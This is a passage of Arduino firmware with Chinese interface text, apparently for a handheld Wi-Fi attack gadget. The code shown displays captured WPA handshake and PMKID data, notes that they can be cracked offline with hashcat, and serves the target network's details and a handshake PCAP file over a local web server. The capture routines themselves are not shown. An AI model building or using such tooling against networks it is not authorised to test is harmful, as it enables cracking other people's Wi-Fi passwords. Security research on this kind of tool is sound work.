    u8g2_for_adafruit_gfx.print(ssidDisplay);
    
    // 显示抓包统计
    u8g2_for_adafruit_gfx.setCursor(5, 35);
    if (quick_capture_mode == 3) {
      u8g2_for_adafruit_gfx.print("PMKID: ");
      if (g_pmkidValid) {
        for (int z = 0; z < 16; z++) { if (g_pmkid[z] < 16) u8g2_for_adafruit_gfx.print("0"); u8g2_for_adafruit_gfx.print(g_pmkid[z], HEX); }
      } else {
        u8g2_for_adafruit_gfx.print("监听中...");
      }
      u8g2_for_adafruit_gfx.setCursor(5, 45);
      u8g2_for_adafruit_gfx.print("(抓到即可离线跑字典)");
    } else {
      u8g2_for_adafruit_gfx.print("握手帧: ");
      u8g2_for_adafruit_gfx.print(capturedHandshake.frameCount);
      u8g2_for_adafruit_gfx.print("/4");
      
      u8g2_for_adafruit_gfx.setCursor(5, 45);
      u8g2_for_adafruit_gfx.print("管理帧: ");
      u8g2_for_adafruit_gfx.print(capturedManagement.frameCount);
      u8g2_for_adafruit_gfx.print("/10");
    }
    
    // 显示运行时间
    u8g2_for_adafruit_gfx.setCursor(5, 55);
    u8g2_for_adafruit_gfx.print("时间: ");
    u8g2_for_adafruit_gfx.print((currentTime - quick_capture_start_time) / 1000);
    u8g2_for_adafruit_gfx.print("s");
    
    display.display();
    lastUpdate = currentTime;
  }
}

// 抓包完成界面
void drawQuickCaptureComplete() {
  int menuState = 0; // 0=启动Web服务, 1=返回主菜单
  
  while (true) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    // 标题
    u8g2_for_adafruit_gfx.setCursor(5, 15);
    u8g2_for_adafruit_gfx.print("抓包完成!");
    
    // 显示统计信息
    u8g2_for_adafruit_gfx.setCursor(5, 25);
    if (quick_capture_mode == 3) {
      u8g2_for_adafruit_gfx.print("PMKID: ");
      for (int z = 0; z < 16; z++) { if (g_pmkid[z] < 16) u8g2_for_adafruit_gfx.print("0"); u8g2_for_adafruit_gfx.print(g_pmkid[z], HEX); }
    } else {
      u8g2_for_adafruit_gfx.print("握手帧: ");
      u8g2_for_adafruit_gfx.print(capturedHandshake.frameCount);
      u8g2_for_adafruit_gfx.print("/4");
    }
    
    u8g2_for_adafruit_gfx.setCursor(5, 35);
    if (quick_capture_mode == 3) {
      u8g2_for_adafruit_gfx.print("hashcat 22000可导入");
    } else {
      u8g2_for_adafruit_gfx.print("管理帧: ");
      u8g2_for_adafruit_gfx.print(capturedManagement.frameCount);
      u8g2_for_adafruit_gfx.print("/10");
    }
    
    u8g2_for_adafruit_gfx.setCursor(5, 45);
    u8g2_for_adafruit_gfx.print("用时: ");
    u8g2_for_adafruit_gfx.print((quick_capture_end_time - quick_capture_start_time) / 1000);
    u8g2_for_adafruit_gfx.print("s");
    
    // 显示菜单选项
    const char* menuItems[] = {"启动Web服务", "返回主菜单"};
    for (int i = 0; i < 2; i++) {
      int y = 55 + i * 12;
      if (i == menuState) {
        display.fillRoundRect(0, y-2, 128, 12, 2, SSD1306_WHITE);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_BLACK);
      } else {
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      }
      u8g2_for_adafruit_gfx.setCursor(5, y + 8);
      u8g2_for_adafruit_gfx.print(menuItems[i]);
    }
    
    display.display();
    
    // 按键处理
    if (digitalRead(KEY_UP_PIN()) == LOW) {
      delay(200);
      if (menuState > 0) menuState--;
    }
    if (digitalRead(KEY_DOWN_PIN()) == LOW) {
      delay(200);
      if (menuState < 1) menuState++;
    }
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      delay(200);
      if (menuState == 0) {
        // 启动Web服务
        startWebServiceForCapture();
        // 显示Web服务信息
        drawWebServiceInfo();
        return;
      } else {
        // 返回主菜单
        return;
      }
    }
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      delay(200);
      return;
    }
    delay(50);
  }
}

// 抓包超时界面
void drawQuickCaptureTimeout() {
  while (true) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    u8g2_for_adafruit_gfx.setCursor(5, 20);
    u8g2_for_adafruit_gfx.print("抓包超时");
    
    u8g2_for_adafruit_gfx.setCursor(5, 35);
    u8g2_for_adafruit_gfx.print("未捕获到完整握手包");
    
    u8g2_for_adafruit_gfx.setCursor(5, 50);
    u8g2_for_adafruit_gfx.print("《 返回主菜单");
    
    display.display();
    
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      delay(200);
      return;
    }
    delay(50);
  }
}

// 启动Web服务用于抓包下载
void startWebServiceForCapture() {
  Serial.println("=== 启动快速抓包Web服务 ===");
  
  // 清理之前的服务
  stopWebServer();
  stopDNSServer();
  disconnectWiFi();
  cleanupClients();
  
  // 等待网络完全断开
  delay(2000);
  
  // 启动AP模式
  Serial.println("启动抓包Web服务AP模式...");
  char channel_str[4];
  sprintf(channel_str, "%d", WEB_UI_CHANNEL);
  
  // 重试机制
  int retryCount = 0;
  bool apStarted = false;
  while (retryCount < 3 && !apStarted) {
    if (WiFi.apbegin(WEB_UI_SSID, WEB_UI_PASSWORD, channel_str, 0)) {
      apStarted = true;
      Serial.println("抓包Web服务AP模式启动成功");
    } else {
      retryCount++;
      Serial.print("抓包Web服务AP模式启动失败，重试 ");
      Serial.print(retryCount);
      Serial.println("/3");
      delay(1000);
    }
  }
  
  if (apStarted) {
    Serial.println("SSID: " + String(WEB_UI_SSID));
    Serial.println("密码: " + String(WEB_UI_PASSWORD));
    Serial.println("信道: " + String(WEB_UI_CHANNEL));
    
    // 等待AP完全启动
    delay(2000);
    
    IPAddress apIp = WiFi.localIP();
    Serial.print("IP地址: ");
    Serial.println(apIp);
    
    // 启动Web服务
    startWebUIServices(apIp);
    
    Serial.println("抓包Web服务启动完成");
  } else {
    Serial.println("抓包Web服务AP模式启动失败，已重试3次");
  }
}

// 发送快速抓包完成页面
void sendQuickCapturePage(WiFiClient& client) {
  String html = "<!DOCTYPE html><html><head>";
  html += "<meta charset='UTF-8'>";
  html += "<meta name='viewport' content='width=device-width, initial-scale=1.0'>";
  html += "<title>快速抓包完成</title>";
  html += "<style>";
  html += "body{font-family:Arial,sans-serif;margin:0;padding:20px;background:#f5f5f5;}";
  html += ".container{max-width:600px;margin:0 auto;background:white;padding:20px;border-radius:8px;box-shadow:0 2px 10px rgba(0,0,0,0.1);}";
  html += "h1{color:#333;text-align:center;margin-bottom:30px;}";
  html += ".status{background:#e8f5e8;border:1px solid #4caf50;padding:15px;border-radius:5px;margin:20px 0;}";
  html += ".info{background:#f0f8ff;border:1px solid #2196f3;padding:15px;border-radius:5px;margin:20px 0;}";
  html += ".btn{display:inline-block;padding:12px 24px;background:#4caf50;color:white;text-decoration:none;border-radius:5px;margin:10px 5px;text-align:center;}";
  html += ".btn:hover{background:#45a049;}";
  html += ".btn-danger{background:#f44336;}";
  html += ".btn-danger:hover{background:#da190b;}";
  html += ".stats{display:grid;grid-template-columns:1fr 1fr;gap:15px;margin:20px 0;}";
  html += ".stat-item{background:#f9f9f9;padding:15px;border-radius:5px;text-align:center;}";
  html += ".stat-value{font-size:24px;font-weight:bold;color:#2196f3;}";
  html += ".stat-label{color:#666;margin-top:5px;}";
  html += "</style></head><body>";
  html += "<div class='container'>";
  html += "<h1>🔐 快速抓包完成</h1>";
  
  // 显示抓包统计信息
  html += "<div class='status'>";
  html += "<h3>抓包统计</h3>";
  html += "<div class='stats'>";
  html += "<div class='stat-item'><div class='stat-value'>" + String(capturedHandshake.frameCount) + "/4</div><div class='stat-label'>握手帧</div></div>";
  html += "<div class='stat-item'><div class='stat-value'>" + String(capturedManagement.frameCount) + "/10</div><div class='stat-label'>管理帧</div></div>";
  html += "<div class='stat-item'><div class='stat-value'>" + String((quick_capture_end_time - quick_capture_start_time) / 1000) + "s</div><div class='stat-label'>抓取时间</div></div>";
  html += "<div class='stat-item'><div class='stat-value'>" + String(globalPcapData.size()) + "B</div><div class='stat-label'>文件大小</div></div>";
  html += "</div></div>";
  
  // 显示目标网络信息
  html += "<div class='info'>";
  html += "<h3>目标网络信息</h3>";
  html += "<p><strong>SSID:</strong> " + _selectedNetwork.ssid + "</p>";
  html += "<p><strong>BSSID:</strong> " + macToString(_selectedNetwork.bssid, 6) + "</p>";
  html += "<p><strong>频道:</strong> " + String(_selectedNetwork.ch) + "</p>";
  html += "<p><strong>抓包模式:</strong> ";
  if (quick_capture_mode == 0) html += "主动模式";
  else if (quick_capture_mode == 1) html += "被动模式";
  else html += "高效模式";
  html += "</p></div>";
  
  // 操作按钮
  html += "<div style='text-align:center;margin:30px 0;'>";
  html += "<a href='/capture/download' class='btn'>📥 下载PCAP文件</a>";
  html += "<a href='/' class='btn btn-danger'>🏠 返回主页</a>";
  html += "</div>";
  
  html += "<div style='text-align:center;color:#666;font-size:14px;'>";
  html += "<p>⚠️ 此功能仅用于安全研究和教育目的，请勿用于非法用途</p>";
  html += "</div></div></body></html>";
  
  String header = "HTTP/1.1 200 OK\r\n";
  header += "Content-Type: text/html; charset=UTF-8\r\n";
  header += "Content-Length: " + String(html.length()) + "\r\n";
  header += "Connection: close\r\n\r\n";
  client.print(header);
  client.print(html);
}

// 发送PCAP文件下载
void sendPcapDownload(WiFiClient& client) {
  if (globalPcapData.empty()) {
    String hdr = "HTTP/1.1 404 Not Found\r\nConnection: close\r\n\r\n";
    client.print(hdr);
    return;
  }
  
  String hdr = "HTTP/1.1 200 OK\r\n";
  hdr += "Content-Type: application/octet-stream\r\n";
  hdr += "Content-Disposition: attachment; filename=\"handshake_" + _selectedNetwork.ssid + ".pcap\"\r\n";
  hdr += "Content-Length: " + String(globalPcapData.size()) + "\r\n";
  hdr += "Connection: close\r\n\r\n";
  client.print(hdr);
  client.write(globalPcapData.data(), globalPcapData.size());
}

// 发送抓包状态API
void sendCaptureStatus(WiFiClient& client) {
  String json = "{";
  json += "\"completed\":" + String(quick_capture_completed ? "true" : "false") + ",";
  json += "\"handshake_frames\":" + String(capturedHandshake.frameCount) + ",";
  json += "\"management_frames\":" + String(capturedManagement.frameCount) + ",";
  json += "\"capture_time\":" + String((quick_capture_end_time - quick_capture_start_time) / 1000) + ",";
  json += "\"file_size\":" + String(globalPcapData.size()) + ",";
  json += "\"target_ssid\":\"" + _selectedNetwork.ssid + "\",";
  json += "\"target_bssid\":\"" + macToString(_selectedNetwork.bssid, 6) + "\",";
  json += "\"target_channel\":" + String(_selectedNetwork.ch) + ",";
  json += "\"capture_mode\":" + String(quick_capture_mode);
  json += "}";
  
  String hdr = "HTTP/1.1 200 OK\r\n";
  hdr += "Content-Type: application/json\r\n";
  hdr += "Content-Length: " + String(json.length()) + "\r\n";
  hdr += "Connection: close\r\n\r\n";
  client.print(hdr);
  client.print(json);
}

// 显示Web服务信息
void drawWebServiceInfo() {
  while (true) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    // 标题
    u8g2_for_adafruit_gfx.setCursor(5, 18);
    u8g2_for_adafruit_gfx.print("已抓取到握手包");
    
    // 显示连接信息
    u8g2_for_adafruit_gfx.setCursor(5, 30);
    u8g2_for_adafruit_gfx.print("继续将启动Web服务");
    
    u8g2_for_adafruit_gfx.setCursor(5, 42);
    u8g2_for_adafruit_gfx.print("以下载握手包");
    
    u8g2_for_adafruit_gfx.setCursor(5, 54);
    u8g2_for_adafruit_gfx.print("《 继续 | 下载");
    
    display.display();
    
    // 按键处理
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      delay(200);
      return;
    }
    delay(50);
  }
}

// 显示Web服务状态
void displayWebServiceStatus() {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  // 标题
  u8g2_for_adafruit_gfx.setCursor(5, 15);
  u8g2_for_adafruit_gfx.print("Web服务已启动");
  
  // 显示目标网络信息
  u8g2_for_adafruit_gfx.setCursor(5, 25);
  u8g2_for_adafruit_gfx.print("目标: ");
  String ssidDisplay = utf8TruncateToWidth(_selectedNetwork.ssid, 76); // 修复：按像素整字截断，中文不再乱码
  u8g2_for_adafruit_gfx.print(ssidDisplay);
  
  // 显示抓包统计
  u8g2_for_adafruit_gfx.setCursor(5, 35);
  u8g2_for_adafruit_gfx.print("握手帧: ");
  u8g2_for_adafruit_gfx.print(capturedHandshake.frameCount);
  u8g2_for_adafruit_gfx.print("/4");
  
  u8g2_for_adafruit_gfx.setCursor(5, 45);
  u8g2_for_adafruit_gfx.print("管理帧: ");
  u8g2_for_adafruit_gfx.print(capturedManagement.frameCount);
  u8g2_for_adafruit_gfx.print("/10");
  
  // 显示Web地址
  u8g2_for_adafruit_gfx.setCursor(5, 55);
  u8g2_for_adafruit_gfx.print("Web: 192.168.1.1");
  
  display.display();
}

